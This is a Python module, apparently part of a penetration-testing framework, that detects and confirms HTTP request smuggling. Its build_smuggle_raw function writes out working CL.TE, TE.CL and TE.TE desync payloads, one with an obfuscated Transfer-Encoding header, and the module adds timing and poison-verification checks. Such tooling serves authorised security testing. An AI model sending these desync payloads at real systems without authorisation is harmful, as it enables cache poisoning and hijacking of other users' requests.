"""HTTP request smuggling — safe timing + poison verify (N13.2).

Stage-1: passive proxy/front-end signatures → ``smuggling_signal`` hypothesis
(≠ Access). Stage-2 CONFIRM: CL.TE / TE.CL / TE.TE **safe timing** differentials
+ optional poison follow-up verify → ``smuggling_poison_proven``.

Hard rails:
- Never destructive upstream teardown (no connection-kill floods, no
  ``Connection: close`` teardown storms, no backend DoS).
- Timing/signal alone ≠ Access; poison needs clean follow-up marker proof.
"""

from __future__ import annotations

import re
import time
from dataclasses import dataclass, field
from typing import Any, Callable

# Front-end / proxy signatures that often imply desync surface.
_PROXY_SIG_RE = re.compile(
    r"(?i)\b(?:"
    r"via:|x-forwarded-|x-cache|cf-ray|cloudflare|akamai|fastly|"
    r"varnish|nginx|haproxy|trafficserver|envoy|aws.?alb|awselb|"
    r"transfer-encoding|http/1\.1.*keep-alive"
    r")\b"
)

_POISON_MARKERS = (
    "blazar_smuggle_poison",
    "smuggling_poison_proven",
    "X-Blazar-Smuggle",
)


@dataclass
class SmuggleProbeResult:
    """Outcome of a safe smuggling timing/poison probe."""

    technique: str
    baseline_s: float = 0.0
    probe_s: float = 0.0
    delta_s: float = 0.0
    signal: bool = False
    poison_proven: bool = False
    tag: str = ""
    note: str = ""
    artifacts: dict[str, Any] = field(default_factory=dict)


def detect_proxy_smuggling_surface(
    *,
    headers_blob: str = "",
    body: str = "",
) -> dict[str, Any]:
    """Passive proxy/HTTP desync surface detect (signal ≠ Access)."""
    blob = f"{headers_blob or ''}\n{body or ''}"
    hit = bool(_PROXY_SIG_RE.search(blob))
    # Explicit dual-header hints.
    has_cl = bool(re.search(r"(?i)content-length\s*:", blob))
    has_te = bool(re.search(r"(?i)transfer-encoding\s*:", blob))
    dual = has_cl and has_te
    detected = hit or dual
    return {
        "detected": detected,
        "proxy_hint": hit,
        "dual_cl_te": dual,
        "tag": "smuggling_signal" if detected else "",
        "signal_only": True,
        "note": (
            f"smuggling_signal proxy_hint={hit} dual_cl_te={dual} "
            "(signal≠Access; no destructive teardown)"
            if detected
            else ""
        ),
    }


def stamp_smuggling_signal(
    state: Any,
    *,
    headers_blob: str = "",
    body: str = "",
    source: str = "smuggling",
    upsert_finding_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """Stamp ``smuggling_signal`` — never Access."""
    verdict = detect_proxy_smuggling_surface(
        headers_blob=headers_blob, body=body
    )
    if not verdict.get("detected"):
        return verdict
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore

    upsert_finding_fn(
        state,
        tag="smuggling_signal",
        source=source,
        note=str(verdict["note"])[:360],
    )
    return verdict


def build_smuggle_raw(
    technique: str,
    *,
    host: str,
    path: str = "/",
    poison_path: str = "/blazar-smuggle-canary",
    marker: str = "blazar_smuggle_poison",
) -> bytes:
    """Build a **safe** HTTP/1.1 desync probe (timing/poison canary only).

    Never includes destructive upstream teardown. Poison prefix is a harmless
    GET to an in-SCOPE canary path for follow-up verification.
    """
    tech = (technique or "CL.TE").strip().upper().replace("_", ".")
    h = (host or "localhost").strip() or "localhost"
    p = path if path.startswith("/") else f"/{path}"
    poison = poison_path if poison_path.startswith("/") else f"/{poison_path}"
    # Prefix request that would be smuggled if desync works.
    prefix = (
        f"GET {poison} HTTP/1.1\r\n"
        f"Host: {h}\r\n"
        f"X-Blazar-Smuggle: {marker}\r\n"
        f"\r\n"
    ).encode("ascii", errors="ignore")

    if tech == "TE.CL":
        # Front-end TE, back-end CL — chunked body with CL mismatch.
        # Safe: no backend kill; short chunk + prefix.
        chunk = b"0\r\n\r\n" + prefix
        head = (
            f"POST {p} HTTP/1.1\r\n"
            f"Host: {h}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {4}\r\n"  # claims short; TE wins on some fronts
            f"Transfer-Encoding: chunked\r\n"
            f"Connection: keep-alive\r\n"
            f"\r\n"
        ).encode("ascii")
        # Body: 1-byte chunk then terminator + prefix (timing desync).
        body = b"1\r\nZ\r\n" + chunk
        return head + body

    if tech == "TE.TE":
        # Obfuscated Transfer-Encoding to confuse one side.
        head = (
            f"POST {p} HTTP/1.1\r\n"
            f"Host: {h}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"Transfer-encoding: cow\r\n"
            f"Connection: keep-alive\r\n"
            f"\r\n"
        ).encode("ascii")
        body = b"1\r\nZ\r\n0\r\n\r\n" + prefix
        return head + body

    # Default CL.TE — front-end CL, back-end TE.
    # Body length matches CL; includes chunk terminator + prefix for TE parsers.
    inner = b"0\r\n\r\n" + prefix
    head = (
        f"POST {p} HTTP/1.1\r\n"
        f"Host: {h}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(inner)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
    ).encode("ascii")
    return head + inner


def classify_smuggling_timing(
    *,
    technique: str,
    baseline_s: float,
    probe_s: float,
    min_delta_s: float = 2.0,
) -> dict[str, Any]:
    """Timing differential → ``smuggling_signal`` (≠ Access / ≠ poison)."""
    delta = float(probe_s) - float(baseline_s)
    hit = delta >= float(min_delta_s)
    tech = (technique or "CL.TE").upper()
    return {
        "ok": hit,
        "proven": False,
        "tag": "smuggling_signal" if hit else "",
        "technique": tech,
        "delta_s": round(delta, 3),
        "reason": (
            f"smuggling_signal technique={tech} timing_delta={delta:.2f}s "
            "(signal≠Access; awaiting poison verify; no destructive teardown)"
            if hit
            else f"no smuggling timing delta for {tech} (delta={delta:.2f}s)"
        ),
    }


def classify_smuggling_poison(
    *,
    followup_status: int,
    followup_body: str = "",
    followup_headers: str = "",
    marker: str = "blazar_smuggle_poison",
) -> dict[str, Any]:
    """Poison verify on clean follow-up — ``smuggling_poison_proven``.

    Requires marker reflected in follow-up response (status or body/headers),
    not merely HTTP 200 on the smuggle request itself.
    """
    blob = f"{followup_headers or ''}\n{followup_body or ''}"
    marker_hit = bool(marker) and marker in blob
    explicit = bool(
        re.search(r"(?i)smuggling_poison_proven", blob)
        or re.search(r"(?i)X-Blazar-Smuggle\s*[:=]\s*" + re.escape(marker), blob)
    )
    # Foreign response (e.g. admin page) after desync also counts when marker set.
    foreign = bool(
        marker_hit
        and followup_status in {200, 201, 302, 401, 403}
        and re.search(
            r"(?i)(?:admin|internal|canary|blazar-smuggle)",
            blob,
        )
    )
    proven = bool(marker_hit and (explicit or foreign or followup_status in {200, 201}))
    if proven:
        return {
            "ok": True,
            "proven": True,
            "tag": "smuggling_poison_proven",
            "reason": (
                f"smuggling_poison_proven marker={marker} "
                f"followup_status={followup_status} "
                "(clean follow-up poison oracle)"
            ),
        }
    return {
        "ok": False,
        "proven": False,
        "tag": "smuggling_signal" if marker_hit else "",
        "reason": (
            f"smuggling follow-up status={followup_status} — "
            "no poison marker (timing/signal≠Access)"
        ),
    }


def smuggle_timing_probe(
    *,
    technique: str,
    baseline_fn: Callable[[], float],
    probe_fn: Callable[[], float],
    min_delta_s: float = 2.0,
) -> SmuggleProbeResult:
    """Run injectable timing probe (unit-test friendly; no live teardown)."""
    tech = (technique or "CL.TE").upper()
    base = float(baseline_fn())
    probe = float(probe_fn())
    verdict = classify_smuggling_timing(
        technique=tech,
        baseline_s=base,
        probe_s=probe,
        min_delta_s=min_delta_s,
    )
    return SmuggleProbeResult(
        technique=tech,
        baseline_s=base,
        probe_s=probe,
        delta_s=float(verdict.get("delta_s") or 0.0),
        signal=bool(verdict.get("ok")),
        poison_proven=False,
        tag=str(verdict.get("tag") or ""),
        note=str(verdict.get("reason") or ""),
        artifacts={"min_delta_s": str(min_delta_s)},
    )


def stamp_smuggling_result(
    state: Any,
    *,
    timing: dict[str, Any] | None = None,
    poison: dict[str, Any] | None = None,
    source: str = "smuggling",
    upsert_finding_fn: Callable[..., Any] | None = None,
    record_access_proof_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """Stamp signal and/or poison-proven + U1 Access when poison holds."""
    if upsert_finding_fn is None:
        from blazar_core.runtime import upsert_finding as upsert_finding_fn  # type: ignore
    if record_access_proof_fn is None:
        from blazar_core.access_oracle import record_access_proof as record_access_proof_fn  # type: ignore

    timing = timing or {}
    poison = poison or {}

    if poison.get("proven"):
        note = str(poison.get("reason") or "smuggling_poison_proven")[:400]
        upsert_finding_fn(
            state, tag="smuggling_poison_proven", source=source, note=note
        )
        record_access_proof_fn(state, source=source, note=note)
        return {"ok": True, "tag": "smuggling_poison_proven", "note": note}

    if timing.get("ok") or timing.get("tag") == "smuggling_signal":
        note = str(timing.get("reason") or "smuggling_signal")[:360]
        upsert_finding_fn(
            state, tag="smuggling_signal", source=source, note=note
        )
        return {"ok": False, "tag": "smuggling_signal", "note": note}

    return {"ok": False, "tag": "", "note": "no smuggling evidence"}


def safe_techniques() -> list[str]:
    """Ordered CL.TE / TE.CL / TE.TE techniques (safe timing only)."""
    return ["CL.TE", "TE.CL", "TE.TE"]


def sleep_s(seconds: float) -> float:
    """Test helper — wall sleep returning elapsed."""
    t0 = time.perf_counter()
    time.sleep(max(0.0, float(seconds)))
    return time.perf_counter() - t0


__all__ = [
    "SmuggleProbeResult",
    "build_smuggle_raw",
    "classify_smuggling_poison",
    "classify_smuggling_timing",
    "detect_proxy_smuggling_surface",
    "safe_techniques",
    "sleep_s",
    "smuggle_timing_probe",
    "stamp_smuggling_result",
    "stamp_smuggling_signal",
]
